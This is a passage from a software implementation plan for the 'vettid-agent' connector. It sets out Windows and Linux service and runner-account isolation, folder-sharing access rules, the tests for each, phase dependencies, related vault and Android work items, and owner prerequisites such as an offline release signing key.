(`SeBatchLogonRight` held, no explicit `SeInteractiveLogonRight`, the console, RDP and network denies in place; a batch logon works and a console or `runas` logon is refused), "password never expires" is set, the passwords meet the local complexity policy and `install` refuses when it cannot make one, and the runners are hidden from the sign-in screen; a runner locked by guessing is reported by `status`; `install` with `seclogon` Disabled succeeds and runs start (0.1.26); after uninstall the runners and their rights are gone and the service SID holds no right through LSA (the grant removed, before the service was deleted); the virtual account's profile, still in use after the service is deleted, is removed by the retry or reported. (0.1.32) **The state folder:** each pairing's service creates its own `agent\<n>` on first start, through the one access entry the installer gives its account on `%ProgramData%\VettID\agent` (list it and make a folder in it, `FILE_ADD_SUBDIRECTORY`; no file, no delete, not inherited; owner decision a, GC #27482). Accepted: a compromised pairing service can create folders (a link among them) under another pairing's names and so block that pairing's install or first start; it can't read or take another pairing's state through this grant (it can list `agent` itself, as any user can), since each state folder is owner-only and checked. (The lead's call, for parts 4 to 7.) So that this stays a block: every elevated command that opens `agent\<n>` (uninstall, upgrade, `status`, a repair) first checks that it is a folder, not a link, owned by that pairing's service account, and otherwise touches nothing in it and says so. **A failed hand-over** (part 4, the lead's call, GC #27521): what comes before the service's first start, and a first start that fails, is undone, last first, and the error names anything that could not be undone. If the runners' hand-over fails after it, the install is kept and exits non-zero. Two cases: a hand-over the service refused or that never reached it leaves runs held ("no runner passwords are stored yet"); one whose answer was lost may have been stored, and then takes effect at the service's next start (AGENT-SEPARATE-ACCOUNT §3), so the install asks the service whether a password generation is stored (the store itself, not the runner slots, which are judged only at the service's start) before it reports; when that answer can't be had either, it says the outcome is unknown and how `status` tells whether runs are held. Either way the install says so in its own text, naming the step and what to do, with only the commands that exist in that release (in vettid/vettid-agent#111: `status`; the texts are in §11, approved 0.1.33); `status` and the stub show runs as held while they are. Ordinary `status` says only whether runs are held now. Tests: both cases (the lost reply with the pair stored and the slots still held before the restart, reported as stored or unknown, never as absent), and that the kept state folder stays owner-only. |
| A5.5a | **`share` for the separate-account mode, Windows** (0.1.17, AG14, Q1 a, Q7 a; card #15814; note §5, §6; after A5.5). `vettid-agent share --name <n> <folder> [--write]` and `share --remove`, only from an elevated administrator's token (the service checks it, as for `pair`; the stub's `share` from the member's own process is refused). The administrator names the folder, never the agent. It gives the pairing's two runner accounts an access-list entry, read-only unless `--write` (read-only is offered first), and an inheritable entry giving the member full control of what a runner writes there; never `Everyone` or `Users`. **The entries are for the two runner accounts only**; the service's own account gets none, and never opens the folder (the launcher does, as the runner, §4.9). **Without `--write`, `share` also adds an explicit, inheritable deny entry for the two runner SIDs** (the lead's call) for `FILE_ADD_FILE`, `FILE_ADD_SUBDIRECTORY`, `FILE_WRITE_ATTRIBUTES`, `FILE_WRITE_EA`, `FILE_DELETE_CHILD`, `DELETE`, `WRITE_DAC` and `WRITE_OWNER`, so write inherited from a parent (for example Authenticated Users: Modify under `C:\`) does not reach them; **A read-only `share` also adds an inheritable `OWNER RIGHTS` entry granting read and execute only** (the lead's call), so a runner that owns files from an earlier `--write` share cannot rewrite their access lists. **`share` warns when another access entry already gives the runners write** and says which. On Linux, switching a share to read-only `chown`s every file owned by the runners in the folder to the member; and, where an ACL deny entry is not available, `share` refuses a folder whose group or other write bits would reach the runners and says why. A folder on a redirected network path, a link or reparse point, a drive root, or one that holds the connector's own folders is refused. (0.1.48; chosen) **Windows' own folders are refused for a share**, by known folder, each as written and by its final path: `FOLDERID_Windows`, `FOLDERID_ProgramFiles` and `FOLDERID_ProgramFilesX86`, with anything inside or above them; `FOLDERID_ProgramData` and `FOLDERID_UserProfiles`, themselves or anything above (a folder inside either goes through the other checks). `share --remove` of a recorded one still works. (0.1.48; chosen) **The elevated `share` command, never the service** (which holds neither privilege and never opens the folder), holds and walks the folder with the backup and restore privileges enabled on one thread of its own, impersonating itself (the process token unchanged), so that a folder whose access list gives Administrators no `WRITE_DAC` can be shared; if reverting fails, that thread is ended, never used again, and the error is reported. `status` lists the shares and `uninstall` removes them. **`share` is for a run's working folder (`cwd`) only**; files in and out need no share (A3.10d). A working folder is usable by an item only when the member has also listed it in the item's `folders` on the phone (AA9); neither alone is enough, and the vault cannot tell what is shared (VAULT-MESSAGING 0.93.0 §10.11). **"Read only" is enforced for the folder a run starts in** (owner decision a, GC #15855): the service refuses a run whose `cwd` matches an entry with `write: false` while this pairing's share grants that folder write, with the NEW text of §11; the member makes the share read-only (`share --name <n> <folder>` without `--write`) or turns the entry's `write` on. **Said plainly:** a run can reach every folder shared with that computer's pairing; an item's list decides where a run may start and where files are copied, not everything a program run there can read; per-item runner accounts would close that and are not the design (Q3 a) | Windows tests (test accounts): a share from the member's normal token refused; the entries are for the two runners only; read-only blocks a write by a runner; a runner's new file is owned or fully controllable by the member; a network, link, root or state folder refused; `status` lists, uninstall removes; a working folder shared and not in the binding, and the reverse, are each `cwd_not_allowed` with the working-folder text; a share is not consulted for inputs or outputs; a run whose `cwd` matches an entry with `write: false` while the share grants write is refused with the §11 text naming the folder and both ways out, and runs once the share is read-only or the entry's `write` is on; a share that grants write to a folder no entry lists is `cwd_not_allowed` as before. (0.1.17, last round) A read-only share adds the deny entry and the `OWNER RIGHTS` entry (read and execute only); with `--write` a run creates a file, the share is switched to read-only, and a run cannot change the file or its ACL; on Linux the same switch `chown`s the file to the member (tested); a folder under `C:\` inheriting Authenticated Users: Modify is refused for a read-only entry until `share` (read-only) adds the deny, then runs; a warning when another entry gives the runners write; on Linux a folder with group or other write bits is refused with the reason; the service's account has no entry. (0.1.46) A run in a member folder (§4.9, steps 1 to 7): each refusal with its text; up to and including the early report, nothing written to the secret pipe for an `env` and a key-file secret, and on the final report the program never resumed; a folder not shared, or shared with write for a read-only entry, refused before `item.run` is sent; with case sensitivity on, a sibling differing only in case refused at the entry, at the share and between them (a share above a narrower entry); an entry typed in other capitals than the folder's refused with its text, before `item.run` is sent where the share shows it; a `cwd` given below the entry in other capitals runs, and its reported final path has the folder's own capitals, also for a runner that can't open the folders above; an entry turned read only, turned to write, and removed while the run waits; a run that spends the item's last use runs; an answer without `folders`, without the entry, with one whose `write` is missing or no boolean, or with one that does not hold `cwd`, starts nothing; no catalog, an item gone, one without a run way, one without `folders`, and a `folders` list that breaks the rules; a `share` command after the arming refused; a record of shared folders that can't be read; a final report that differs from the early one. (0.1.48) The Windows folder, Program Files, a folder inside each, ProgramData and the Users folder are each refused; a folder inside ProgramData and one inside a profile are shared; a folder whose list gives Administrators no `WRITE_DAC` is shared, and afterwards the command's process token has neither privilege enabled |
| A5.6 | **Linux service, runners and installer for the separate-account mode** (0.1.16, AG14; card #15760; note §2, §3, §4, §5; after A5.5; moved forward from A5; its Linux design, reviewed before the run helper's and the key sealing's code: AGENT-LINUX-RUNTIME, draft). Per pairing, `vettid-agent install --name <n> --member <user>` as root: the member named and confirmed, names unique on the computer (a second install of a name is refused; an upgrade is `vettid-agent install --upgrade --name <n>`); system users `vettid-c-<8 hex>` and `vettid-r-<8 hex>-1`, `-2` (the hash of A3.10a (8)) (fixed, not `DynamicUser=`); a systemd system service on demand with socket activation (`ListenStream=/run/vettid-agent/<n>.sock`, `SocketUser=` the connector's account, `SocketGroup=` a group holding only the member, `SocketMode=0660`); the channel's Unix-socket end (the service compares the peer's uid from `SO_PEERCRED` with the recorded one, never the pid; the stub and the elevated `pair`, `forget` and `status` each `lstat` the socket, refuse a link and check the owner and the root-owned parent, accepting root or the connector's account as the server; no path or configuration from the stub, A3.10a); state in `/var/lib/vettid-agent/<n>/`, 0700; an administrator-only configuration file (`--run-path`, `--run-env`), with the `--run-path` check against the member and every non-administrator (§4.9); program files in `/usr/local/libexec` (root-owned), every folder up the path checked; keys by `LoadCredentialEncrypted=` sealed to the TPM 2.0, the data key generated by the elevated `pair` (§4.2; a key-handling change with its own independent review before code, §9 rule 6; without a TPM 2.0, owner c on GC #15786: `install` stops unless `--no-tpm` is named, then systemd's host key (root-readable, not hardware-bound), said in `install`'s output and in `status`; `--no-tpm` on a machine with a TPM 2.0 is refused; tested both ways); **every program, pinned or not, must sit in an administrator-only folder** (owner a, GC #15787), each folder up its path checked as the `--run-path` rule does (POSIX: no group or other write bit, owner root); the version exchange of A3.10a; logs to the journal under the pairing's name with only the name, the tool, the outcome code and a resolved program path (0.1.41) except the one event AGENT-SEPARATE-ACCOUNT §3 "Logs" (0.1.19) allows: a run ended because the member was found an administrator (Administrators on Windows, `member_is_admin` on Linux) adds its request id, slot and process count; `Restart=on-failure` at most a few times a minute; the access session unknown after a resume until `vault.status` answers; the service stops by the stop rule of §4.9. A service whose connector **or a runner** account is the member's or an administrator's refuses runs and proxies and `status` says why. **Elevated commands:** `pair` and `forget` run as `/usr/bin/sudo /usr/local/libexec/vettid-agent/vettid-agent <command>`, both by absolute path, and the service accepts them only from peer uid 0, and admits root or the member's group for no tool (A3.10a); `share` is not built (it comes with the Q1 cards; until then runs use `work/` only). **The run helper:** a root service on a root-owned socket only the connector's account may open (peer uid checked) that takes, over `SCM_RIGHTS`, the program's sealed copy (§4.9), the run's standard streams and the secret's descriptor, makes the run's `work/`, `tmp/` and `secret/` under a root-owned run root (0711, outside the connector's 0700 folder), owned by the slot's runner, 0700, writes the `file` secret from the descriptor, and starts the program as the runner in its own session with `no_new_privs`, supplementary groups reset and only the environment the connector built; it takes no path or argument it does not pass on, reads the runner uids from root-owned configuration, and never starts anything as root for a run (the administrator checks run `sudo` as root, AGENT-LINUX-RUNTIME §11.5, 0.1.20). Each run is its own cgroup (`Delegate=yes`), killed as a whole. **Slot cleanup:** a slot is used again only when every process of its runner is gone; then the runner's files in `/tmp`, `/var/tmp` and `/dev/shm` and its scheduled jobs (cron, `at`, systemd user timers) are removed; a slot whose cleanup cannot be confirmed stays out of use and `status` says so (the tool's text is in §11). The README says which tools a runner can use and how to install tools for all users where only an administrator can change them; a member's own installs (nvm, pyenv, cargo or rustup in the home folder) and the SSH agent are not usable by a run. The uninstaller removes the service, the users, their processes, the group and socket access and the state folder: it takes the lock, stops the service, ends the runners' processes, sweeps, then runs the elevated `forget`'s steps (`state-wipe` as the connector's account, the sealed key replaced; on any failed seal it overwrites and removes the credential itself, and it reports the actual key outcome); a failed `state-wipe` stops it before anything else is removed (the owner's a, GC #29750; the sweeper and the credential's removal come first, the lead's exceptions), a state folder left non-empty after a good wipe keeps the connector's account and group and is named for removal by hand (the lead's choice), and Linux has no `--keys-overwrite` (Windows changed in 0.1.35, A5.5; Linux 0.1.38, the rest the lead's choice, AGENT-LINUX-RUNTIME §13; not built yet). The run helper takes its own independent review before it merges (§9 rule 6) | Linux tests: the helper starts a program only as a runner uid and never as root for a run; a run inherits only its standard streams (every other descriptor close-on-exec); a daemon forked by one run (`setsid nohup`) is gone before the next run starts; a file a run leaves in `/tmp`, `/var/tmp` or `/dev/shm` and a cron job, an `at` job or a systemd user timer it makes are gone before the next run, and a cleanup that cannot be confirmed keeps the slot out of use with `status` saying so; the socket refuses another user and a stub refuses a link or a server of another owner; `pair` from the member's normal process speaking the protocol directly is refused, and an elevated `pair` (under `sudo`) from an administrator account that is not the member works; the member's account cannot read the state, the run root or a run's secret; a second install of a name is refused and `--upgrade` keeps the state; the logs hold no value, argument, `cwd`, code, SAS or address; a connector or runner account made the member's refuses runs and proxies; a pinned program in a folder the member can change, or whose parent the member can change, is refused with the §11 text, and the same file moved to a root-owned folder and approved runs; `--no-tpm`: `install` without it stops on a machine with no TPM 2.0, with it installs with the notice and `status` shows the host key, and with it on a machine with a TPM 2.0 is refused; a root caller that is not the member gets no tool answers; install and uninstall leave nothing behind (listed in the README; on Linux, except a state folder left non-empty after a good wipe, which uninstall keeps with the connector's account and group and reports, and a test for each case); a run or proxy tool in a connector with no service installed answers `separate_account_required`, and a stub whose channel is missing answers any tool with the "No service" text (A3.10a's split) (0.1.17, fix round) The user names are the hash forms; a colliding hash is refused; a `\` in a `cwd`, input or output path is refused by the connector on POSIX with a plain notice. |

### A6 — Staging with the Android app (after AA1–AA5, §7.2)

*Status: not started; it waits for AA1 to AA5 in the Android app.*

Checklist in `docs/STAGING-CHECKLIST.md` in vettid-agent, run with a
**staging test account** on the Android staging app on a test phone:
pair by copying the code, compare the SAS, approve with a session;
share items with the agent by an agent share rule (its only grant in
A6, ANDROID-PLAN 0.1.53 decisions 2 and 3), made with the password;
use an item shared with the agent (ask, then auto: the auto step once
AV9 is in a staging release, ANDROID-PLAN decision 17); approve and
deny referred requests in Approvals; see the agent's activity in History
(`agents`); end the session, revoke, resume after a suspension, unlink.
**Exit A6** is the owner running the checklist in person.

### What blocks what

| Phase | Blocked by |
|---|---|
| A0, A1 | AG0–AG3 answered |
| A2.2 (without the owning-goroutine workaround) | AV1, AV2 (§7.1); not blocking: the workaround of §3.2 |
| A2.4, A3.4 | a dev stack that runs on the implementing machine (memory, §9 rule 8) |
| A4 | AG5's v1.1 confirmed |
| A1.5's manual round trip | the signed app bundle of A5 (the owner's App ID and Developer ID provisioning profile, §8 item 3) |
| A3.5 | AV7 in a staging release |
| A3.7, A3.8a, A3.8b, A3.9 | AV9 (and AV10 for A3.8a and A3.8b, AV11 for A3.9) in a staging release; AA7 and AA8 for the staging checklist (A6) |
| A5.2, A5.3 (macOS) | the owner's YubiKey keys and Apple Developer ID (§8 items 2–3) |
| A5.4 | A5.3; the owner's Developer ID Installer certificate (§8 item 3); AGENT-SEPARATE-ACCOUNT approved (vettid.org #539). macOS runs and proxies (A3.8a, A3.8b, A3.9 on macOS) wait for it (the owner's Q4 c) |
| A3.10a | AG14 (decided); test accounts on a Windows machine (§4.8). Nothing else |
| A3.10b | A3.10a (the check of the connector's account is done, vettid/vettid-agent#53; route B at 0.1.19, GC #15936; replaced by route A, owner's a on GC #22341, measured in vettid/vettid-agent#77 at 1edfce7) |
| A3.10c | A3.10b |
| A5.5 | A3.10c (and A3.10b); a Windows test machine where the agent may add accounts and services |
| A3.8b, A3.9 (0.1.16) | A5.5 (owner edits #1002, #1003 applied 2026-11-21), on top of the rows above. In the separate-account mode only (AG14): Windows after A3.10a to A3.10c and A5.5, Linux after A5.6, macOS after A5.4 and the row below (the owner's Q4 c) |
| AV12 (0.1.17) | VAULT-MESSAGING 0.93.0 approved and merged; AV9 and AV10 (built). A vault release with 0.93.0, whose catalog carries `folders`, before any connector sends `cwd` (for a member folder), `inputs` or `output`; (0.1.46) for a member-folder `cwd`, a vault release with 0.100.31, whose `item.run` answer carries `folders` |
| AV13 (0.1.47) | VAULT-MESSAGING 0.101.0 approved and merged. A vault release with 0.101.0 before any connector sends `git` |
| A5.5a (0.1.17) | A5.5 |
| A3.10d (0.1.17) | A3.10c, AV12 (no share is needed for files) |
| A3.10e (0.1.17) | A3.10c; (0.1.47) VAULT-MESSAGING 0.101.0 approved and merged, and AV13 in a vault release. Transfers are off by default: a setting in the service's administrator-only configuration turns them on, and only once that vault release is out, a whole push with https to a real server (a throwaway repository) has passed and A3.10e's runner-environment test passes (chosen; no vault capability names this). (0.1.49) Built so far is only the constant in the program (§4.9), which no setting changes; whether the setting is still needed is decided with the switch-on (card GC #35144) |
| AA9 (0.1.17) | AV12 in a staging release; AA7 and AA8 |
| A5.6 | A3.10a (the channel); A5.5 first in order (Windows first); the run helper's and the key sealing's independent reviews; the owner's answer on a machine without a TPM 2.0 (c, GC #15786). Gates Linux runs and proxies only |
| macOS runs and proxies (A3.8b, A3.9 on macOS; 0.1.16) | A5.4, plus A5.6's Unix socket end and run-helper design and the macOS pieces not yet carded (AG14), on top of A3.10a |
| A5.3 (Windows) | the business entity and its Authenticode certificate (§8 item 4) |
| A6 | Android AA1–AA5 on staging (§7.2), ANDROID-PLAN's "Devices & agents" approved; its "auto" step: AV9 in a staging release (ANDROID-PLAN 0.1.53 decision 17) |
| Production | a production release whose channel lists `leash` (§11.10.8, STAGING-DEVELOPMENT-PLAN §2.4) and the Android work in a production app |

## 7. Work outside vettid-agent

### 7.1 vettid-vault (reference client and dev stack; AV6–AV8 in the enclave)

Each its own small vettid-vault PR, by an agent working in that
repository. AV1–AV5 do not change the enclave or need a release; AV6,
AV7 and AV8 change the enclave and ship in a staging release.

| # | Task | Spec | Why | Blocks |
|---|---|---|---|---|
| AV1 | **Save before acknowledging**: a `Config.Persist func(state []byte) error` called after a collected batch is handled and before its acks (an error leaves the batch unacknowledged, to be collected again) (0.1.9) **Built:** vettid-vault #111 and #112 (merged 2026-10-18). (0.1.13) **Follow-up built:** vettid-vault #283 (merged 2026-11-20), `Config.PersistBatch func(state []byte, batch []*envelope.Inner) error`, used instead of `Persist` when set: the same contract, and also given the responses and events handled and not yet saved, oldest first (again after a failed save). Under `Persist` the connector saw a batch's events only after the ack, so state it derives from them (grant sets, `device.session.granted` and `.ended`, `device.unlinked`) could be lost by a crash in between; vettid-agent #46 saves through it. | §8.3 (the vault's rule; the same reasoning for a device) | `client.Poll` acks each message right after handling it; a crash before the caller's `Save` loses a rekey, a token or `device.paired` that the relay will not deliver again | — (workaround in A2.2) |
| AV2 | **One collecting loop**: `(*Device).Run(ctx)` collects (long poll or WebSocket) and dispatches; `Request`, `Op`, `WaitEvent` and `LeashPresent` wait on it when it runs, instead of collecting themselves (0.1.9) **Built:** vettid-vault #114 (merged 2026-10-18). | §8.1 | Concurrent tool calls in a daemon each collect today, and whichever collects first consumes the others' messages into the shared buffer | — (workaround in A2.2) |
| AV3 | **Approvals and retries**: `AwaitResponse` extends its wait to `approval.waiting`'s `exp` for its request and exposes the `approval_id`; an optional application retry reusing the inner id, at most twice | §6.8 step 1, §8.1, §8.6 | Today a referred request times out on the caller's deadline and is never retransmitted | — |
| AV4 | **Wallet out of the import graph**: move `client/wallet.go` (and its `vms/btc` use) to `client/wallet` (0.1.9) **Built:** vettid-vault #110 (merged 2026-10-18). | — | Importers of `client` compile btcsuite and decred secp256k1 for nothing | — |
| AV5 | **Dev stack for a non-phone app**: document (README "Local dev stack") how `vaultctl` enrolls a second test vault, creates and unlocks its credential and pairs an agent with grants; add a control endpoint only if a step cannot be done with `vaultctl` (0.1.9) **Built:** vettid-vault #116 (merged 2026-10-18). | §6.7, §10.11 | The connector's integration tests need a member's app that can sign grants; the dev stack's peer has no credential | A2.4 |
| AV6 | **The bound on access-session prompts** (VAULT-MESSAGING 0.40.0, §7.3 Q3): a `device.session.request` within 10 minutes of the device's last accepted one is answered `too_soon` (`{allowed_after}`), notifies no app and records no feed item, and does not replace a pending request; tests for each case. An enclave change: in the next staging release (0.1.9) **Built:** vettid-vault #109 (merged 2026-10-17); it ships in the staging releases from S17 on (S16 was not published). | §6.8, §10.3 | `hSessionRequest` (`vault/access.go`) notifies the apps and records a high-priority feed item for every request; only "newest replaces older" bounded them | — |
| AV7 | **Grant-set sequence numbers** (VAULT-MESSAGING 0.41.0 §10.11). (0.1.13) **Built:** vettid-vault #210, with follow-ups #211 and #212 (merged 2026-11-10). One counter in the vault's sealed state; every change to an agent's grant set (a grant issued, replaced or revoked, a share rule of the agent set or deleted, a grant revoked with its connection, suspension, resumption, the set a pairing completes with) takes its next value; `leash.grant.updated` and the agent's `leash.grant.list` answer carry it as `grant_seq`; never reset, never reused; tests for each change and for a re-paired agent | §10.11, §8.4 | Without it, a `leash.grant.list` answer sent before a revocation can arrive after it and bring the grant back | A3.5 |
| AV8 | **The device's own session in `vault.status`** (VAULT-MESSAGING 0.41.0 §10.2). (0.1.13) **Built:** vettid-vault #183 (merged 2026-11-02, VAULT-MESSAGING 0.82.5). `vault.status` to a desktop or agent also returns `session: {session_id, expires_at}` for the caller's own current access session, or `null`; never another device's | §10.2, §6.8 | An agent has no message that returns its own session; the connector probes with `leash.grant.list` (§4.3 step 4) | — |
| AV9 | **Ways to use a secret: settings, catalog, reveal off** (VAULT-MESSAGING 0.42.0 §10.11). (0.1.13) **Built:** vettid-vault #270 to #272 (merged 2026-11-19), with #278 (2026-11-20: a reveal's answer cached without its values), not yet in a staging release. `leash.item.set` and `.list`, the settings per agent and item, the unlock window to widen, deletion when the item is no longer included, `sync.event{leash.item.changed}`; `ways`, `programs` and `hosts` in `catalog`; `item.get` only with `reveal` (`way_not_allowed`, counted as refused) and always referred; `approval.pending{flags}`; every existing agent item starts with `["use"]`. (0.1.10, VAULT-MESSAGING 0.85.3) `programs` entries are `{program, sha256?, path?, env}`, no two matching one path: the pin (`sha256` and `path`) recorded by the vault, never the app, when the member approves a run flagged `program_unrecorded` or `program_changed`, and kept or dropped (never set) by `leash.item.set`; `env` names checked by the name rule, adding one widens; the catalog's entries with the pinned `path`, never the hash | §10.11, §10.12, §6.8 | `item.get` hands every included item's value to the agent's app, which may keep it in its history | A3.7 |
| AV10 | **`item.run`** (§10.11). (0.1.13) **Built:** vettid-vault #273 to #275 (merged 2026-11-19), with #278 to #280 (2026-11-20: the answer cached without the value, launchers and evaluators flagged `shell`, no `~` in a program's last element), not yet in a staging release. Checks of `program`, `argv`, `cwd`, `how`, `name` and `env`; `programs` binding (`program_not_allowed`); referral when `each`, unbound, or a shell or interpreter; `flags` (`shell`, `inline_code`, `unbound_program`); (0.1.10, VAULT-MESSAGING 0.85.3) `sha256` checked against the matched entry, a missing pin, or a different hash or path, referred with `program_unrecorded` or `program_changed` (with `previous_sha256` and `previous_path`) and recorded on approval; a run whose settings changed while it waited decided again; `env` names only from the matched entry's `env`, none for an unbound item (`env_not_allowed`, counted as refused); the code-loading names refused; the windows and `uses` counted; `leash.item.run` audited and in the feed. Tests for each refusal, each flag and each referral case | §10.11 | The second way needs the value released to the connector for one approved command | A3.8a, A3.8b |
| AV11 | **`item.proxy`** (§10.11). (0.1.13) **Built:** vettid-vault #276 (merged 2026-11-19), with #278 (the answer cached without the value), not yet in a staging release; as built in VAULT-MESSAGING 0.91.1. Always referred; `host` among the item's `hosts`; `seconds` bounded by 3,600 and the access session; a value that is not header-safe refused; `leash.item.proxy` audited and in the feed; tests for each | §10.11 | The third way needs the value released to the connector for one host and a bounded time | A3.9 |
| AV12 | **Member folders and files in and out** | VAULT-MESSAGING 0.93.0 §10.11 (card #15811, GC #15810) | Not built. `folders` in a run binding (`leash.item.set`, `leash.item.list`, the catalog), `cwd` optional in `item.run`, `cwd_not_allowed`, `inputs` and `output`, the `member_folder` and `member_files` flags and the `folders` member of `approval.pending`; tests as the section lists them. The catalog's `folders` (empty when none) is the signal that a vault is 0.93.0 or later; no capability name is added (S10). (0.1.46) VAULT-MESSAGING 0.100.31: the `item.run` answer's `folders` (card GC #33800), before a connector release runs in a member folder | A3.10d, A5.5a's use of folders, AA9 |
| AV13 | **Git transfers** (0.1.47, draft) | VAULT-MESSAGING 0.101.0 §10.11 "Git transfers" (card #15815) | Not built. `git` in `item.run` and its form checks, the URL's canonical form (the table's rows as tests), branch names and the pattern `prefix/*`, a git entry's `user`, transfer pins (recorded on approval, narrowed or widened only as the section says, widening and `user` in the unlock window, resting through a new version of git, dropped with the entry's `program`), a run of a git entry without `git` always referred, the flags `git_transfer`, `git_unrecorded`, `git_pins_full`, `git_pins`, `git` in the approval and the answer, the exception to referral; tests as the section lists them |

### 7.2 vettid-android (ANDROID-PLAN "Devices & agents", owner approval)

ANDROID-PLAN lists Devices & agents as a later drawer entry and a later
phase (§4 "Drawer", §6 "Calls, devices/agents/LEASH, … follow v1").
Before any of this is built, ANDROID-PLAN needs a "Devices & agents"
section with screens and texts, approved by the owner (§7.4). The
connector's staging phase A6 needs AA1–AA5. (0.1.7) Specified in
ANDROID-PLAN 0.1.53 §4 "Devices & agents", approved by the owner
(2026-10-20); its decision 14 lists the VAULT-MESSAGING gaps it found
(no list of pending pairings, access requests and approvals; no
`device_id` in `device.pair.approve`'s answer; unnamed codes for ended
ones).

| # | Work | Spec | Today |
|---|---|---|---|
| AA1 | **Devices & agents screen**: `device.list` (name, role, last active, access session and its end), unlink (`device.unlink`, with a confirmation), end an access session (`device.session.end{device_id}`) | §10.3, §6.8 | none |
| AA2 | **Pair an agent**: `device.pair.create{role: "agent"}`, the QR and the code with Copy and Share (the code expires in 10 minutes); (0.1.22) with `form: "code"`, the 8-character code with Copy and Share, and the link as the fallback (ANDROID-PLAN 0.1.143), `device.pair.pending` → the SAS comparison screen ("Does the agent show 123 456?"), reject (`device.pair.reject`), approve with a first access session length (`session_seconds`); (0.1.7) no initial grants (ANDROID-PLAN 0.1.53 decision 2: an agent's reading permissions are share rules, AA4, made right after; `device.pair.approve{grants}` refuses `items.read`, and owner-type grants wait for A4), so the approval needs no unlock window | §6.7, §10.3, §10.11 | QR kinds parsed only |
| AA3 | **An agent's permissions**: list (`leash.grant.list{agent_id}`), add or change (`leash.grant.issue`, within the unlock window: scope, Ask me each time / Allow automatically, connections, per hour / per day for `auto`, ends, status lifetime), revoke (`leash.grant.revoke`), resume after a suspension (`leash.agent.resume`); `sync.event` `leash.grant.changed`, `.revoked`, `leash.agent.suspended` | §10.11 | none |
| AA4 | **Agent share rules** (`items.read`): the share-rule editor with an agent as subject, including `per_hour` and `per_day` (agent rules only, ANDROID-PLAN §4 rule editor note; VAULT-MESSAGING 0.23.0) | §10.12, §10.11 | model only (`ShareSubject.agentId`) |
| AA5 | **Approvals for agents**: approve (not only decline) `device.session.pending` with a changeable length, and `approval.pending` for an agent's `agent.request` (say which item, "read" or "use", and which agent) and for delegable owner types; replace "This version of the app does not pair desktops or agents, so it can only decline." | §6.8, §10.3 | decline only |
| AA6 | **Feed and History**: details for `leash.*` (`leash.rate_limited`, `leash.referrals_limited`, `leash.agent.suspended`, `leash.item.read`, `leash.item.used`, summaries), which today open "Not available in this version of the app" (ANDROID-PLAN §4 feed table); the `agents` History category | §10.9, §10.11 | texts only |
| AA7 | **How an agent may use an item** (AG13): per agent and included item, the ways (use always; run, proxy, "May be shown to agents", all off by default), the allowed programs and "Ask me before each run", (0.1.10) for each program the variables it may receive (none by default, adding one is a widening) and whether its fingerprint is recorded, with a way to forget it, the API hosts and the header (name and prefix); widening asks for the password (unlock window); `leash.item.set`, `.list`, `sync.event{leash.item.changed}`. Not started. Acceptance: each setting round-trips; widening without the unlock window asks for the password; narrowing does not; the reveal switch shows the history warning before it turns on | §10.11 | none |
| AA8 | **Approvals for the new ways** (AG13): `approval.pending` for `item.run` (program, every argument unabridged, directory, how the secret is passed, extra variables, the `shell`, `inline_code` and `unbound_program` warnings; (0.1.10) the program's fingerprint, and for `program_unrecorded` that approving lets later runs of this exact file follow the item's settings, for `program_changed` the old fingerprint and path beside the new and that the program changed or moved), `item.proxy` (host, header name and prefix, (0.1.14) these three from `approval.pending`'s `proxy` member, never the app's own copy of the settings, and Deny only when it is missing; the length from the body's `seconds`, which the vault may cut to the access session's end) and `item.get` (the history warning). Not started. Acceptance: screenshots for each kind and flag in the PR; a long or non-printable argument is shown in full, escaped, never cut | §6.8, §10.11 | none |
| AA9 | **Member folders and files on a run** (0.1.17, Q1 a, Q9 a; ANDROID-PLAN 0.1.135; card #15812 Android, #15813 iOS): in AA7's run settings, (0.1.21) "Folders for runs with this item" (ANDROID-PLAN 0.1.137; it was "Folders this program may use"), each folder read-only first with a switch for write; and in AA8's run approval, the folder with "read only" or "can change files", the input files and the output folder with the names to copy back. Not built; needs AV12 | ANDROID-PLAN §4 "Devices & agents", IOS-PLAN | Not started |

IOS-PLAN places devices and agents in its "Later" list, following
Android; nothing here blocks on iOS.

### 7.3 Spec questions (answered by the owner, 2026-10-17)

| # | Question | Where | Answer |
|---|---|---|---|
| Q1 | LEASH §3.4 says the connector "MUST report a cryptographic hash of its binary to the vault during enrollment and periodically thereafter", while VAULT-MESSAGING §10.11 puts binary attestation "out of the vault's scope", so no message carries it | LEASH §3.4; §10.11 | **Recorded as a known difference** in LEASH-IMPLEMENTATION ("Platform binding and binary attestation"): a self-reported hash proves little without hardware attestation. Revisited with reproducible, signed builds (A5) |
| Q2 | The proof of possession a relying party asks for (§10.11 verification step 6) has no defined format, and LEASH §3.3 leaves the MCP carriage "to be specified" | §10.11; LEASH §3.3 | **Waits**: presentation to other tool servers stays out of v1 (AG5) |
| Q3 | Nothing bounded how often a paired desktop or agent may send `device.session.request`; each one is a high-priority prompt on the member's phone | §6.8 | **VAULT-MESSAGING 0.40.0**: at most one accepted request per device every 10 minutes, others answered `too_soon` with `allowed_after` and shown to no app; built in AV6. The connector keeps AG8's own bound and treats `too_soon` as "ask again after `allowed_after`" |
| Q4 | A device offline longer than its standing token and the relay's message retention cannot deposit to its vault again | §7.1, §7.2 | **VAULT-MESSAGING 0.40.0 §7.2**: re-pairing is the way back (§4.6) |
| Q5 | §6.7 said an agent "learns [its initial grants] in `leash.grant.updated`", which the vault sends only within an access session (§10.11) | §6.7, §10.11 | **VAULT-MESSAGING 0.40.0 §6.7**: the agent fetches its grants with `leash.grant.list` whenever a session starts (as §4.5 does) |

### 7.4 vettid.org (owner approval)

- ANDROID-PLAN: the "Devices & agents" section of §7.2 (screens, texts,
  the History details), as its own version. (0.1.7) AA1–AA5 in
  ANDROID-PLAN 0.1.53, approved by the owner (2026-10-20); the History
  details (AA6) and
  the ways to use a secret (AA7, AA8) follow.
- STAGING-DEVELOPMENT-PLAN §5 row 3: record AG0 and this plan.
- LEASH-IMPLEMENTATION "Connector": rewritten when A3 is on staging (an
  MCP server; the platform binding of AG3; Q1's deviation).
- PQC-MIGRATION §4 row 5: name the connector's release signing as the
  first user of the release root (AG4).
- A page for the connector's downloads and signature verification, with
  the release public key, when A5 ships (the site's logs and their
  readers are unchanged).
- The spec questions of §7.3.

## 8. Owner prerequisites

1. **Decisions**: all of §2 decided or accepted (2026-10-17); the §7.3 questions answered (2026-10-17).
2. **Release signing key** (AG4): generated and held offline by the
   owner on a YubiKey (owner decision, 2026-10-18; the tag-signing key
   too); its public key in vettid-agent's `allowed_signers` and published
   on vettid.org. The implementing agent never creates, reads or asks
   for signing material.
3. **Apple**: a Developer ID Application certificate in the owner's team
